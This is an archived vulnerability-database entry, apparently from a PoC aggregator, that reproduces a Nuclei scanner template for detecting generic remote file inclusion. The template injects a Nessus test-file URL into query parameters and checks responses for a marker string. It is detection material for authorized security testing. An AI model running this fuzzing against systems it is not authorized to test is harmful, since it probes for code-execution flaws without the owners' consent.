---
title: 'generic-rfi: Generic Remote File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: generic-rfi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/rfi/generic-rfi.yaml
biupoc_url: https://poc.biu.life/ti/vnodZ7UcKWOPqS0aHPgkIiQOTENg3Cu1rXrXI0wSTUBg9SYCTXKtx6IQn7ynjzwlsAri_LkgWB7RdHlHfw
references:
- https://www.cgisecurity.com/2009/06/generic-remote-file-inclusion-attack-detection.html
- https://www.tenable.com/plugins/nessus/39469
- https://www.imperva.com/learn/application-security/rfi-remote-file-inclusion/
- https://www.invicti.com/learn/remote-file-inclusion-rfi
- https://www.levelblue.com/blogs/spiderlabs-blog/modsecurity-advanced-topic-of-the-week-remote-file-inclusion-attack-detection
- https://en.wikipedia.org/wiki/File_inclusion_vulnerability
- https://www.offsec.com/metasploit-unleashed/file-inclusion-vulnerabilities/
- https://github.com/daffainfo/AllAboutBugBounty/blob/master/Remote%20File%20Inclusion.md
- http://projects.webappsec.org/Remote-File-Inclusion
- https://www.indusface.com/learning/file-inclusion-attacks-lfi-rfi/
---

# generic-rfi: Generic Remote File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vnodZ7UcKWOPqS0aHPgkIiQOTENg3Cu1rXrXI0wSTUBg9SYCTXKtx6IQn7ynjzwlsAri_LkgWB7RdHlHfw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：generic-rfi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: generic-rfi

info:
  name: Generic Remote File Inclusion
  author: m4lwhere
  severity: high
  reference:
    - https://www.invicti.com/learn/remote-file-inclusion-rfi/
  metadata:
    max-request: 1
  tags: rfi,dast,oast,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      rfi:
        - "https://rfi.nessus.org/rfi.txt"

    fuzzing:
      - part: query
        mode: single
        fuzz:
          - "{{rfi}}"

    stop-at-first-match: true
    matchers:
      - type: word
        part: body  # Confirms the PHP was executed
        words:
          - "NessusCodeExecTest"
# digest: 4b0a004830460221008b6ae75bff51d0f717fa022b5a9f6f75ac545b873262f391be1b844bddb24d67022100f8b9d9ccf60276b6eb0ab6d0bda976c53f8218b73f2b78012d8c15daae36b43a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_generic-rfi-generic-remote-file-inclusion.yaml`](../../pocs/2025/2025_generic-rfi-generic-remote-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/rfi/generic-rfi.yaml
- https://www.cgisecurity.com/2009/06/generic-remote-file-inclusion-attack-detection.html
- https://www.tenable.com/plugins/nessus/39469
- https://www.imperva.com/learn/application-security/rfi-remote-file-inclusion/
- https://www.invicti.com/learn/remote-file-inclusion-rfi
- https://www.levelblue.com/blogs/spiderlabs-blog/modsecurity-advanced-topic-of-the-week-remote-file-inclusion-attack-detection
- https://en.wikipedia.org/wiki/File_inclusion_vulnerability
- https://www.offsec.com/metasploit-unleashed/file-inclusion-vulnerabilities/
- https://github.com/daffainfo/AllAboutBugBounty/blob/master/Remote%20File%20Inclusion.md
- http://projects.webappsec.org/Remote-File-Inclusion
- https://www.indusface.com/learning/file-inclusion-attacks-lfi-rfi/
